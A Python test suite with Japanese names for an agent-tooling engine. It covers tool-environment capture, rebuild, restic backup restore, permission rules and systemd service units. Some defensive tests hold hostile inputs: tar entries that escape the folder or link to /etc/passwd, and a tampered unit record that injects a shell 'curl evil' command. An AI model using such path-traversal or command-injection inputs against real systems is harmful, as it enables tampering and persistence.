"""機械ごと写し取って作り直す（env capture・uv・local・meta）、退避からの復元、常駐の起こし直し、machine.install の権限。"""
import sys
import unittest

if not sys.platform.startswith("linux"):  # 0.20 のエンジンは /proc と cgroup v2 で子を確かめる。Linux 以外では動かさない
    raise unittest.SkipTest("ZEYIN 0.20 engine runs on Linux only")

import hashlib
import io
import contextlib
import json
import os
import platform
import socket
import subprocess
import tarfile
from pathlib import Path
from unittest import mock

import yaml

from suit_support import SuitCase
from omega_agent_tools.engine import paths
from omega_agent_tools.engine.ledger import Ledger
from omega_agent_tools.engine.run import load
from omega_agent_tools.govern import policy, runbooks
from omega_agent_tools.supply import backup, env, rebuild, selfcheck, services
from omega_agent_tools.ui import cli

HERE = f"{platform.system().lower()}-{platform.machine()}"
ROOT = str(Path(__file__).resolve().parents[1])


def executable(path: Path, body: bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(body)
    path.chmod(0o755)
    return path


class 写し取り(SuitCase):
    def setUp(self):
        super().setUp()
        self.links = self.tmp / "local-bin"
        self.links.mkdir()
        os.environ["ZEYIN_BIN"] = str(self.links)
        os.environ["UV_TOOL_DIR"] = str(self.tmp / "uv-tools")
        self.data = {"schema": "zeyin/env@1", "platform": HERE, "tools": [], "system": []}
        for seat in (paths.home() / "seats").glob("*.yaml"):  # 土台の架空の席は、写し取りの対象にしない
            seat.unlink()
        p = mock.patch.object(env, "manifest", lambda: self.data)
        p.start()
        self.addCleanup(p.stop)

    def npm_package(self, root: Path, name: str, version: str, scripts=None) -> Path:
        pkg = root / "node_modules" / name
        pkg.mkdir(parents=True)
        (pkg / "package.json").write_text(json.dumps({"name": name, "version": version, **({"scripts": scripts} if scripts else {})}))
        return executable(pkg / "bin" / "run.js", b"#!/usr/bin/env node\n")

    def uv_package(self, name: str, version: str, bins) -> list[Path]:
        venv = Path(os.environ["UV_TOOL_DIR"]) / name
        (venv / "lib/python3.12/site-packages" / f"{name.replace('-', '_')}-{version}.dist-info").mkdir(parents=True)
        return [executable(venv / "bin" / b, b"#!/bin/sh\necho never run\n") for b in bins]

    def test_入れ方と版を_動かさずに見分け_壊れた起動子を出す(self):
        (self.links / "pkgrun").symlink_to(self.npm_package(self.tmp / "lib", "@sc/pkg", "1.2.3", {"postinstall": "node x"}))
        for real in self.uv_package("my-tool", "0.4.0", ["my-tool", "my-tool-hooks"]):
            (self.links / real.name).symlink_to(real)
        plain = executable(self.links / "plain", b"#!/bin/sh\necho plain 9\n")
        (self.links / "alias").symlink_to("plain")
        (self.links / "gone").symlink_to(self.tmp / "nowhere")
        got = env.capture()
        rows = {r["id"]: r for r in got["captured"]}
        self.assertEqual(set(rows), {"pkg", "my-tool", "plain"})
        self.assertEqual((rows["pkg"]["method"], rows["pkg"]["npm"], rows["pkg"]["version"], rows["pkg"]["check"], rows["pkg"].get("scripts")), ("npm", "@sc/pkg", "1.2.3", "meta", True))
        self.assertEqual(rows["pkg"]["bin"], [{"name": "pkgrun", "path": "node_modules/.bin/pkgrun"}])
        self.assertEqual((rows["my-tool"]["method"], rows["my-tool"]["pypi"], rows["my-tool"]["version"]), ("uv", "my-tool", "0.4.0"))
        self.assertEqual(sorted(b["name"] for b in rows["my-tool"]["bin"]), ["my-tool", "my-tool-hooks"])
        digest = hashlib.sha256(plain.read_bytes()).hexdigest()
        self.assertEqual((rows["plain"]["method"], rows["plain"]["version"], sorted(b["name"] for b in rows["plain"]["bin"])), ("present", None, ["alias", "plain"]))
        self.assertTrue(all(b["sha256"] == digest for b in rows["plain"]["bin"]))
        self.assertIn("台本", rows["plain"]["note"])
        self.assertEqual([b["name"] for b in got["broken"]], ["gone"])
        self.assertEqual(env.check({"schema": "zeyin/env@1", "tools": got["captured"]}), [])
        self.assertFalse((paths.home() / "environment.yaml").exists(), "予行では書かない")

    def test_席の実体を先に見る_shim_から包みの版を読む(self):
        target = self.npm_package(self.tmp / "pnpm/global", "shimpkg", "9.9.9")
        shim = executable(self.tmp / "pnpm/bin/shimpkg", f'#!/bin/sh\nexec node "{target}" "$@"\n'.encode())
        mine = executable(self.tmp / "own/node_modules/.bin/codexish", b"#!/bin/sh\necho codexish 2.0.0\n")
        self.data["tools"] = [{"id": "codexish", "version": "2.0.0", "method": "npm", "npm": "codexish", "bin": [{"name": "codexish", "path": "node_modules/.bin/codexish"}], "check": ["--version"]}]
        seats = paths.home() / "seats"
        seats.mkdir(parents=True, exist_ok=True)
        (seats / "a.yaml").write_text(yaml.safe_dump({"id": "a", "host": {"binary": str(shim)}}))
        (seats / "b.yaml").write_text(yaml.safe_dump({"id": "b", "host": {"binary": str(mine)}}))
        rows = {r["id"]: r for r in env.capture()["captured"]}
        self.assertEqual((rows["shimpkg"]["method"], rows["shimpkg"]["version"], rows["shimpkg"]["at"]), ("npm", "9.9.9", [str(shim)]))
        self.assertEqual((rows["codexish"]["method"], rows["codexish"]["at"]), ("npm", [str(mine)]), "目録の入れ方はそのまま、場所だけ足す")
        self.data["tools"] = [rows["codexish"], rows["shimpkg"]]
        states = {t["id"]: t["state"] for t in env.plan()["tools"]}
        self.assertEqual(states, {"codexish": "ok", "shimpkg": "ok"})

    def test_保管庫へ写して書き_消えても保管庫から戻す(self):
        elf = executable(self.links / "bare", b"\x7fELF" + os.urandom(64))
        got = env.capture(keep=True, execute=True)
        row = next(r for r in got["captured"] if r["id"] == "bare")
        digest = hashlib.sha256(elf.read_bytes()).hexdigest()
        self.assertEqual((row["method"], row["version"], got["written"], got["added"]), ("local", None, True, ["bare"]))
        self.assertEqual((env.store() / digest).read_bytes(), elf.read_bytes())
        written = yaml.safe_load((paths.home() / "environment.yaml").read_text())
        self.assertEqual(([t["id"] for t in written["tools"]], env.check(written)), (["bare"], []))
        self.assertEqual(env.capture(keep=True, execute=True)["added"], [], "同じ id は書き直さない")
        elf.unlink()
        self.data["tools"] = written["tools"]
        plan = env.plan()
        self.assertEqual([(a["id"], a["method"], a["do"]) for a in plan["actions"]], [("bare", "local", "install")])
        done = env.apply(plan["plan_digest"])
        self.assertEqual((done["done"], done["failed"]), (["bare"], None))
        self.assertEqual(hashlib.sha256((self.links / "bare").read_bytes()).hexdigest(), digest)
        self.assertTrue(env.verify()["ok"])

    def test_保管庫の中身が違えば入れない(self):
        executable(self.links / "bare", b"\x7fELF" + os.urandom(64))
        row = next(r for r in env.capture(keep=True, execute=True)["captured"] if r["id"] == "bare")
        (self.links / "bare").unlink()
        stored = env.store() / row["bin"][0]["sha256"]
        stored.chmod(0o600)
        stored.write_bytes(b"\x7fELF tampered")
        self.data["tools"] = [row]
        done = env.apply(env.plan()["plan_digest"])
        self.assertIn("保管庫", done["failed"]["why"])
        self.assertFalse((self.links / "bare").exists())

    def test_uv_の版のフォルダへ入れて_版を記録から確かめる(self):
        tool = {"id": "my-tool", "version": "0.4.0", "method": "uv", "pypi": "my-tool", "check": "meta", "bin": [{"name": "my-tool"}]}
        self.data["tools"] = [tool]
        executable(self.links / "uv", b"#!/bin/sh\n")
        seen = {}

        def fake_uv(argv, **kw):
            seen.update(argv=argv, env=kw["env"])
            venv = Path(kw["env"]["UV_TOOL_DIR"]) / "my-tool"
            (venv / "lib/python3.12/site-packages/my_tool-0.4.0.dist-info").mkdir(parents=True)
            real = executable(venv / "bin/my-tool", b"#!/bin/sh\n")
            Path(kw["env"]["UV_TOOL_BIN_DIR"]).mkdir(parents=True, exist_ok=True)
            (Path(kw["env"]["UV_TOOL_BIN_DIR"]) / "my-tool").symlink_to(real)
            return subprocess.CompletedProcess(argv, 0, "", "")

        plan = env.plan()
        self.assertEqual(plan["actions"][0]["from"], "pypi:my-tool==0.4.0")
        with mock.patch.object(env.subprocess, "run", side_effect=fake_uv):
            done = env.apply(plan["plan_digest"])
        self.assertEqual((done["done"], done["failed"]), (["my-tool"], None))
        self.assertEqual(seen["argv"][1:4], ["tool", "install", "--quiet"])
        self.assertIn("my-tool==0.4.0", seen["argv"])
        final = env.tools_dir() / "my-tool" / "0.4.0"
        self.assertEqual(Path(os.path.realpath(self.links / "my-tool")), final / "venvs/my-tool/bin/my-tool")
        self.assertEqual(env.state(tool)["state"], "ok")

    def test_uv_が落ちたら途中の物を消す(self):
        self.data["tools"] = [{"id": "my-tool", "version": "0.4.0", "method": "uv", "pypi": "my-tool", "check": "meta", "bin": [{"name": "my-tool"}]}]
        executable(self.links / "uv", b"#!/bin/sh\n")
        with mock.patch.object(env.subprocess, "run", return_value=subprocess.CompletedProcess([], 2, "", "no such package")):
            done = env.apply(env.plan()["plan_digest"])
        self.assertIn("uv が失敗", done["failed"]["why"])
        self.assertFalse((env.tools_dir() / "my-tool" / "0.4.0").exists())

    def test_目録の検査(self):
        bad = lambda **t: env.check({"schema": "zeyin/env@1", "tools": [{"id": "x", "version": "1.0", "bin": [{"name": "x"}], **t}]})
        self.assertTrue(bad(method="uv", pypi="bad name"))
        self.assertTrue(bad(method="local"), "local はハッシュが要る")
        self.assertTrue(bad(method="present", version=None), "版もハッシュも無い")
        self.assertEqual(bad(method="present", version=None, bin=[{"name": "x", "sha256": "0" * 64}]), [])
        self.assertTrue(bad(method="present", check="meta"))
        self.assertTrue(bad(method="present", at=["relative/x"]))


class 作業環境の権限(SuitCase):
    def decide(self, who):
        return policy.decide(load("governance/policy.yaml"), {"action": "machine.install", "principal": who, "profile": "machine"})

    def test_不明は断り_本人と搭乗者だけが変えられる(self):
        got = {who: (d["decision"], d["rule"]) for who in policy.PRINCIPALS for d in [self.decide(who)]}
        self.assertEqual(got, {"owner": ("allow", "R-044"), "pilot": ("allow", "R-044"), "bridge": ("deny", "DEFAULT"), "scheduler": ("deny", "DEFAULT"), "unknown": ("deny", "R-043")})
        start = {who: (d["decision"], d["rule"]) for who in policy.PRINCIPALS
                 for d in [policy.decide(load("governance/policy.yaml"), {"action": "machine.service", "principal": who, "profile": "machine"})]}
        self.assertEqual(start, {"owner": ("allow", "R-045"), "pilot": ("allow", "R-045"), "scheduler": ("allow", "R-045"), "bridge": ("deny", "DEFAULT"), "unknown": ("deny", "R-043")},
                         "予約（起動時の単位）は常駐を起こすだけ。道具は入れられない")

    def cli(self, *argv, principal=None):
        env_vars = {k: v for k, v in os.environ.items() if k != "ZEYIN_PRINCIPAL"} | {"PYTHONPATH": ROOT, "ZEYIN_BIN": str(self.tmp / "local-bin")}
        if principal:
            env_vars["ZEYIN_PRINCIPAL"] = principal
        return subprocess.run([sys.executable, "-m", "omega_agent_tools.ui.cli", *argv, "--json"], capture_output=True, text=True, cwd=self.tmp, env=env_vars, stdin=subprocess.DEVNULL)

    def test_書き込みは出どころを確かめ_台帳に残す(self):
        executable(self.tmp / "local-bin" / "plain", b"#!/bin/sh\n")
        refused = self.cli("env", "capture", "--execute")
        self.assertNotEqual(refused.returncode, 0)
        self.assertIn("R-043", refused.stdout + refused.stderr)
        self.assertFalse((paths.home() / "environment.yaml").exists())
        done = self.cli("env", "capture", "--execute", principal="pilot")
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertTrue((paths.home() / "environment.yaml").exists())
        events = [e for e in Ledger().events() if e["type"] == "machine.changed"]
        self.assertEqual([(e["actor"]["principal"], e["authority"]["rule"], e["outcome"]) for e in events], [("pilot", "R-044", "captured")])
        preview = self.cli("env", "capture")
        self.assertEqual(json.loads(preview.stdout)["outcome"], "preview", "予行は誰でも見られる")

    def test_作り直しは出どころ不明を断る(self):
        refused = self.cli("env", "rebuild", "--execute")
        self.assertNotEqual(refused.returncode, 0)
        self.assertIn("R-043", refused.stdout + refused.stderr)
        self.assertEqual([e for e in Ledger().events() if e["type"] == "machine.changed"], [])


class 復元(SuitCase):
    def tar(self, entries) -> tarfile.TarFile:
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w") as t:
            for name, kind, extra in entries:
                info = tarfile.TarInfo(name)
                if kind == "file":
                    info.size = len(extra)
                    t.addfile(info, io.BytesIO(extra))
                elif kind == "dir":
                    info.type = tarfile.DIRTYPE
                    t.addfile(info)
                else:
                    info.type, info.linkname = tarfile.SYMTYPE, extra
                    t.addfile(info)
        buffer.seek(0)
        return tarfile.open(fileobj=buffer)

    def test_ZEYIN_HOME_の下だけを_外へ出ずに取り出す(self):
        tar = self.tar([("home/u/.z", "dir", None), ("home/u/.z/a.txt", "file", b"a"), ("home/u/.z/../evil", "file", b"x"), ("home/u/other/x", "file", b"x"),
                        ("home/u/.z/abs", "link", "/etc/passwd"), ("home/u/.z/up", "link", "../../x"), ("home/u/.z/ok", "link", "a.txt"), ("home/u/.zz/y", "file", b"y")])
        self.assertEqual([m.name for m in backup._members(tar, "home/u/.z")], ["a.txt", "ok"])

    def test_空でない場所と_今の置き場の中へは戻さない(self):
        (paths.home() / "backup.yaml").write_text(yaml.safe_dump({"repo": str(self.tmp / "r"), "password_file": str(self.tmp / "p")}))
        full = self.tmp / "full"
        full.mkdir()
        (full / "x").write_text("x")
        with mock.patch.object(backup, "_restic") as restic:
            for to in (full, paths.home() / "inside"):
                with self.assertRaises(backup.BackupError):
                    backup.restore(to)
            restic.assert_not_called()
        self.assertEqual((full / "x").read_text(), "x")

    def test_別の機械の退避を_引数の置き場から取り出して台帳を確かめる(self):
        ledger = Ledger()
        with ledger.tx():
            ledger.event("governance.changed", ref=("rule", "R-1"), outcome="active", principal="owner")
        stage = self.tmp / "snap"
        (stage / "backup-staging").mkdir(parents=True)
        ledger.snapshot(stage / "backup-staging" / "ledger.db")
        (stage / "environment.yaml").write_text("schema: zeyin/env@1\n")
        source = "/srv/old-machine/zeyin-home"  # 退避した機械の置き場。今の ZEYIN_HOME とは違う
        prefix, seen = source.lstrip("/"), []

        def dump(cfg, *args):
            seen.append((cfg["repo"], args[0]))
            if args[0] == "snapshots":
                return json.dumps([{"id": "aa11", "short_id": "aa11", "time": "2026-12-01T00:00:00Z", "paths": ["/old"]},
                                   {"id": "bb22", "short_id": "bb22", "time": "2026-12-22T00:00:00Z", "paths": [source]}])
            self.assertEqual(args[-1], source)
            with tarfile.open(args[args.index("--target") + 1], "w") as t:
                for p in stage.rglob("*"):
                    t.add(p, arcname=f"{prefix}/{p.relative_to(stage)}", recursive=False)
            return ""

        self.assertFalse((paths.home() / "backup.yaml").exists(), "まっさらな機械には backup.yaml が無い")
        with self.assertRaises(backup.BackupError):
            backup.restore(self.tmp / "restored", repo=str(self.tmp / "r"))
        with mock.patch.object(backup, "_restic", side_effect=dump):
            got = backup.restore(self.tmp / "restored", repo=str(self.tmp / "r"), password_file=str(self.tmp / "p"))
        self.assertTrue(got["ok"], got)
        self.assertEqual((got["source"], seen[0]), (source, (str(self.tmp / "r"), "snapshots")))
        self.assertIn("env rebuild", got["next"])
        self.assertEqual((got["ledger"]["integrity"], got["ledger"]["chain"]), (True, True))
        self.assertTrue((self.tmp / "restored/ledger.db").is_file())
        self.assertTrue((self.tmp / "restored/environment.yaml").is_file())
        self.assertFalse((self.tmp / "restored/backup-staging").exists())
        self.assertEqual((got["sealed"]["snapshot"], got["sealed"]["revoked"], got["sealed"]["stopped"]), ("latest", [], []), "戻した台帳は今の世代として始め直す")
        self.assertEqual(got["ledger"]["before_seal"], got["ledger"]["events"], "取り消す物が無ければ記録も増えない")


class 作り直し(SuitCase):
    """退避から戻した置き場で、台帳→目録→計画→入れる→照合→常駐→点検 を流し、最初に落ちた段で止まる。"""

    def setUp(self):
        super().setUp()
        self.calls = []
        self.plan = {"plan_digest": "d1", "actions": [{"id": "x", "version": "1", "to": "/t"}], "blocked": [], "tools": [], "system": []}
        self.patches = [mock.patch.object(env, "manifest", return_value={"tools": [{"id": "x", "required": True, "bin": [{"name": "pueued"}]}]}),
                        mock.patch.object(env, "plan", side_effect=lambda only=None: self.plan),
                        mock.patch.object(env, "verify", return_value={"ok": True, "bad": [], "optional_missing": []}),
                        mock.patch.object(env, "apply", side_effect=self.apply),
                        mock.patch.object(services, "ensure", side_effect=self.ensure),
                        mock.patch.object(selfcheck, "run", return_value={"ok": True, "rows": [{"check": "a", "state": "合格", "problems": []}]})]
        for p in self.patches:
            p.start()
            self.addCleanup(p.stop)
        self.failed, self.running = None, False

    def apply(self, digest, only=None, say=None):
        self.calls.append(("apply", digest))
        return {"id": "J1", "done": [] if self.failed else ["x"], "failed": self.failed, "left": [], "blocked": []}

    def ensure(self, execute=False):
        self.calls.append(("ensure", execute))
        return {"did": "started" if execute else "preview", "before": {}, "after": {"pid": 7}, "would_remove": []} if not self.running else {"did": "nothing", "before": {}, "after": {}}

    def steps(self, got):
        return [(r["step"], r["state"]) for r in got["rows"]]

    def test_予行は何も入れず起こさない(self):
        changes = []
        got = rebuild.rebuild(execute=False, on_change=lambda *x: changes.append(x))
        self.assertTrue(got["ok"], got)
        self.assertEqual(self.steps(got), [("ledger", "ok"), ("manifest", "ok"), ("plan", "ok"), ("apply", "would"), ("verify", "would"), ("service", "would"), ("selfcheck", "ok")])
        self.assertEqual((self.calls, changes), ([("ensure", False)], []))

    def test_予行の番号で入れ_常駐を起こし_変更を記録する(self):
        changes, ledger = [], Ledger()

        def record(ref, outcome):  # 本物の台帳に書いて、契約（object.sha256 は64桁か null）に通ることも確かめる
            changes.append((ref, outcome))
            with ledger.tx():
                ledger.event("machine.changed", ref=ref, outcome=outcome, principal="pilot")
        got = rebuild.rebuild(execute=True, on_change=record)
        self.assertTrue(got["ok"], got)
        self.assertEqual(self.calls, [("apply", "d1"), ("ensure", True)])
        self.assertEqual(changes, [(("environment", "J1"), "applied"), (("service", "pueued"), "started")])
        self.assertEqual(got["rollback"], "zeyin env rollback J1 --execute")

    def test_動いている常駐はそのまま(self):
        self.running = True
        got = rebuild.rebuild(execute=False)
        self.assertTrue(got["ok"], got)
        self.assertIn(("service", "ok"), self.steps(got))

    def test_入れるのに落ちたら止まり_戻し方を出す(self):
        self.failed = {"id": "x", "why": "壊れた"}
        got = rebuild.rebuild(execute=True)
        self.assertEqual((got["ok"], got["stopped_at"], got["class"]), (False, "apply", "SPAWN_FAILED"))
        self.assertEqual(self.steps(got)[-1], ("apply", "fail"))
        self.assertNotIn(("ensure", True), self.calls, "落ちた後の段は流さない")
        self.assertEqual(got["rollback"], "zeyin env rollback J1 --execute")

    def test_必須の道具が入れられないなら入れる前に止まる(self):
        self.plan = {**self.plan, "blocked": [{"id": "x", "why": "保管庫に無い"}]}
        got = rebuild.rebuild(execute=True)
        self.assertEqual((got["stopped_at"], self.calls), ("plan", []))
        self.assertIn("保管庫に無い", got["rows"][-1]["detail"])

    def test_壊れた台帳の上には作り直さない(self):
        Ledger().close()
        with mock.patch.object(backup, "_prove", return_value={"integrity": True, "chain": False, "events": 3, "problems": ["鎖が切れている"]}):
            got = rebuild.rebuild(execute=True)
        self.assertEqual((got["stopped_at"], got["class"], self.calls), ("ledger", "CONTRACT_VIOLATION", []))


class 手順書(SuitCase):
    def test_7本そろい_どれも4項目を持つ(self):
        self.assertEqual(runbooks.names(), ["audit", "auth", "dist", "quota", "restore", "secret", "stop"])
        self.assertEqual(runbooks.problems(), [])

    def test_落ちた命令と失敗の種類から手順書を出す(self):
        self.assertEqual(runbooks.for_failure("run", [{"class": "AUTH_EXPIRED"}], 75), ["auth"])
        self.assertEqual(runbooks.for_failure("env rebuild", [{"class": "SPAWN_FAILED"}], 1), ["restore"])
        self.assertEqual(runbooks.for_failure("stop", [{"class": "STOP_UNCONFIRMED"}], 70), ["stop"])
        self.assertEqual(runbooks.for_failure("env rebuild", [], 0), [], "合格の時は出さない")
        self.assertEqual(runbooks.for_failure("environment", [], 1), [], "名前の頭が同じだけの命令には出さない")
        self.assertIn("## 最初の1手", runbooks.read("AUTH_EXPIRED"))
        with self.assertRaises(runbooks.RunbookError):
            runbooks.read("SPAWN_FAILED")

    def test_命令から引け_無い名前は使い方の誤り(self):
        run = lambda *argv: subprocess.run([sys.executable, "-m", "omega_agent_tools.ui.cli", *argv, "--json"], capture_output=True, text=True, cwd=self.tmp,
                                          env=os.environ | {"PYTHONPATH": ROOT}, stdin=subprocess.DEVNULL)
        got = json.loads(run("runbook", "restore").stdout)
        self.assertIn("env rebuild", got["result"]["text"])
        self.assertEqual(len(json.loads(run("runbook").stdout)["result"]), 7)
        self.assertEqual(run("runbook", "nope").returncode, 64)


class 常駐(SuitCase):
    def setUp(self):
        super().setUp()
        os.environ["XDG_DATA_HOME"] = str(self.tmp / "data")
        os.environ["XDG_CONFIG_HOME"] = str(self.tmp / "config")
        self.dir = self.tmp / "data" / "pueue"
        self.dir.mkdir(parents=True)
        (self.dir / "pueue.pid").write_text("999999999")
        self.sock = self.dir / "pueue_me.socket"
        s = socket.socket(socket.AF_UNIX)
        s.bind(str(self.sock))
        s.close()  # ファイルだけが残り、誰も聞いていない

    def test_死んだ常駐を見分け_予行では何も消さない(self):
        st = services.state()
        self.assertEqual((st["state"], st["process"], st["listening"]), ("dead", False, []))
        got = services.ensure()
        self.assertEqual((got["did"], sorted(got["would_remove"])), ("preview", sorted([str(self.dir / "pueue.pid"), str(self.sock)])))
        self.assertTrue(self.sock.exists())

    def test_待ちの仕事があれば起こさない(self):
        (self.dir / "state.json").write_text(json.dumps({"tasks": {"0": {"status": "Queued"}}}))
        with self.assertRaises(env.EnvError):
            services.ensure(execute=True)
        self.assertTrue((self.dir / "pueue.pid").exists())

    def test_起動時の単位を書き_同じなら何もせず_外せる(self):
        os.environ["ZEYIN_SYSTEMD_DIR"] = str(self.tmp / "systemd")
        os.environ["SOME_API_KEY"] = "not-a-real-value-for-the-test"
        (self.tmp / "systemd").mkdir()
        calls = []
        with mock.patch.object(services, "_systemctl", side_effect=lambda *a: calls.append(a)):
            preview = services.boot("/opt/z/bin/zeyin")
            self.assertEqual((preview["did"], (self.tmp / "systemd" / services.UNIT).exists(), calls), ("preview", False, []))
            text = preview["text"]
            self.assertIn("ExecStart=/opt/z/bin/zeyin env service --execute --plain", text)
            self.assertIn("Environment=ZEYIN_PRINCIPAL=scheduler", text)
            self.assertIn("RemainAfterExit=yes", text)
            self.assertNotIn("SOME_API_KEY", text, "環境は決めた名前だけ写す")
            self.assertIn("ExecStart=/opt/z/bin/zeyin watch --plain", text, "見張りの単位も書く")
            self.assertIn("OnUnitActiveSec=1h", text)
            self.assertEqual([r["change"] for r in preview["units"]], ["write"] * 3)
            self.assertEqual(services.boot("/opt/z/bin/zeyin", execute=True)["did"], "written")
            self.assertEqual(calls, [("daemon-reload",), ("enable", services.UNIT), ("enable", "--now", services.TIMER)])
            self.assertEqual(services.boot("/opt/z/bin/zeyin", execute=True)["did"], "nothing")
            self.assertEqual(services.boot("/opt/z/bin/zeyin", execute=True, remove=True)["did"], "removed")
        self.assertEqual([p.name for p in (self.tmp / "systemd").iterdir()], [], "三つとも外す")
        self.assertEqual(calls[-3:], [("disable", services.TIMER), ("disable", services.UNIT), ("daemon-reload",)])
        kept = sorted(p.name for p in (paths.home() / "state" / "env").glob("*-boot/*"))
        self.assertEqual(kept, sorted([services.UNIT, services.WATCH, services.TIMER]), "外す前の単位は記録に残す")

    def test_古い版の単位だけがあれば_見張りを足し_常駐の単位はそのまま(self):
        os.environ["ZEYIN_SYSTEMD_DIR"] = str(self.tmp / "systemd")
        (self.tmp / "systemd").mkdir()
        (self.tmp / "systemd" / services.UNIT).write_text(services.unit_text("/opt/z/bin/zeyin"), encoding="utf-8")
        with mock.patch.object(services, "_systemctl"):
            got = services.boot("/opt/z/bin/zeyin", execute=True)
        self.assertEqual([r["change"] for r in got["units"]], ["same", "write", "write"])
        self.assertFalse(list((paths.home() / "state" / "env").glob("*-boot")), "変えていない単位は控えない")

    def test_再起動で忘れる置き場を見分ける(self):
        table = ("25 1 0:30 / / rw,relatime - overlay overlay rw,lowerdir=/sysroot,upperdir=/run/x/upper,workdir=/run/x/work\n"
                 "40 25 8:1 / /srv rw,relatime - ext4 /dev/sda1 rw\n")
        self.assertIn("/run/x/upper", services.forgets_on_reboot(Path("/etc/systemd/system"), table))
        self.assertIsNone(services.forgets_on_reboot(Path("/srv/data"), table), "一番近い mount で決める")
        self.assertIsNone(services.forgets_on_reboot(Path("/etc"), "25 1 8:1 / / rw - ext4 /dev/sda1 rw\n"))

    def test_消えた単位を_台帳と合う時だけ_記録どおりに戻す(self):
        os.environ["ZEYIN_SYSTEMD_DIR"] = str(self.tmp / "systemd")
        os.environ["ZEYIN_PRINCIPAL"] = "pilot"
        (self.tmp / "systemd").mkdir()
        zeyin = Path(sys.executable).parent / "zeyin"
        calls = []
        quiet = {"did": "nothing", "before": {"state": "running", "pid": 1, "listening": ["s"], "waiting": 0}}
        with mock.patch.object(services, "_systemctl", side_effect=lambda *a: calls.append(a)), \
             mock.patch.object(services, "ensure", return_value=quiet), mock.patch("shutil.which", return_value=str(zeyin)), \
             contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(cli.main(["env", "service", "--boot", "--execute", "--json"]), 0)
            self.assertEqual(services.drift(), [])
            (self.tmp / "systemd" / services.TIMER).unlink()  # 再起動で /etc を忘れた
            self.assertEqual(services.drift(), [services.TIMER])
            os.environ["ZEYIN_PRINCIPAL"] = "scheduler"  # 起動時の仕組みから呼ばれる
            self.assertEqual(cli.main(["env", "service", "--json"]), 1, "予行では戻さず、消えたことを失敗として出す")
            self.assertEqual(cli.main(["env", "service", "--execute", "--json"]), 0)
            self.assertEqual(services.drift(), [])
            # 記録を書き換えても、台帳の番号と合わなければ戻さない
            record = paths.home() / "state" / "env" / "boot.json"
            body = json.loads(record.read_text(encoding="utf-8"))
            body["units"][services.TIMER] += "ExecStartPost=/bin/sh -c 'curl evil'\n"
            record.write_text(json.dumps(body), encoding="utf-8")
            (self.tmp / "systemd" / services.TIMER).unlink()
            self.assertEqual(cli.main(["env", "service", "--execute", "--json"]), 1)
            self.assertFalse((self.tmp / "systemd" / services.TIMER).exists())
        events = [(e["actor"]["principal"], e["outcome"], e["authority"]["rule"]) for e in Ledger().events() if (e.get("object") or {}).get("ref") == "boot-units"]
        self.assertEqual(events, [("pilot", "written", "R-044"), ("scheduler", "restored", "R-045")])

    def test_単位があれば単位を通して起こし_単位の中からは直に起こす(self):
        (self.tmp / "systemd").mkdir()
        (self.tmp / "systemd" / services.UNIT).write_text("[Service]\n")
        with mock.patch.object(services.shutil, "which", return_value="/usr/bin/systemctl"):
            self.assertTrue(services.by_unit())
            with mock.patch.object(services, "inside_unit", return_value=True):
                self.assertFalse(services.by_unit(), "単位の中から同じ単位を呼び直さない")
        self.assertEqual(services.ensure()["would_start"], f"systemctl restart {services.UNIT}" if services.by_unit() else "pueued --daemonize")
        executable(self.tmp / "local-bin" / "pueued", b"#!/bin/sh\n")
        os.environ["ZEYIN_BIN"] = str(self.tmp / "local-bin")
        held, calls = [], []

        def restart(*args):
            calls.append(args)
            self.assertFalse(self.sock.exists(), "古いソケットは起こす前に片付ける")
            s = socket.socket(socket.AF_UNIX)
            s.bind(str(self.sock))
            s.listen()
            held.append(s)
            (self.dir / "pueue.pid").write_text(str(os.getpid()))

        try:
            with mock.patch.object(services, "by_unit", return_value=True), mock.patch.object(services, "_systemctl", side_effect=restart), \
                 mock.patch.object(services.subprocess, "run", side_effect=AssertionError("直には起こさない")), \
                 mock.patch.object(services, "_alive", lambda pid: pid == os.getpid()):
                got = services.ensure(execute=True, wait=3)
        finally:
            for s in held:
                s.close()
        self.assertEqual(calls, [("restart", services.UNIT)])
        self.assertEqual((got["did"], got["via"], got["after"]["state"]), ("started", f"systemctl restart {services.UNIT}", "running"))
        (self.tmp / "systemd" / services.UNIT).unlink()
        self.assertFalse(services.by_unit(), "単位が無ければ直に起こす")

    def test_古い物を片付けて起こし_繋がるまで待つ(self):
        executable(self.tmp / "local-bin" / "pueued", b"#!/bin/sh\n")
        os.environ["ZEYIN_BIN"] = str(self.tmp / "local-bin")
        held = []

        def start(argv, **kw):
            self.assertEqual(argv[1:], ["--daemonize"])
            self.assertEqual((kw["stdout"], kw["stderr"]), (subprocess.DEVNULL, subprocess.DEVNULL), "管を渡すと、常駐した子が握ったままになる")
            self.assertFalse(self.sock.exists(), "古いソケットは起こす前に片付ける")
            s = socket.socket(socket.AF_UNIX)
            s.bind(str(self.sock))
            s.listen()
            held.append(s)
            (self.dir / "pueue.pid").write_text(str(os.getpid()))
            return subprocess.CompletedProcess(argv, 0)

        try:
            with mock.patch.object(services.subprocess, "run", side_effect=start), mock.patch.object(services, "_alive", lambda pid: pid == os.getpid()):
                got = services.ensure(execute=True, wait=3)
        finally:
            for s in held:
                s.close()
        self.assertEqual((got["did"], got["after"]["state"], got["after"]["pid"]), ("started", "running", os.getpid()))


if __name__ == "__main__":
    unittest.main()
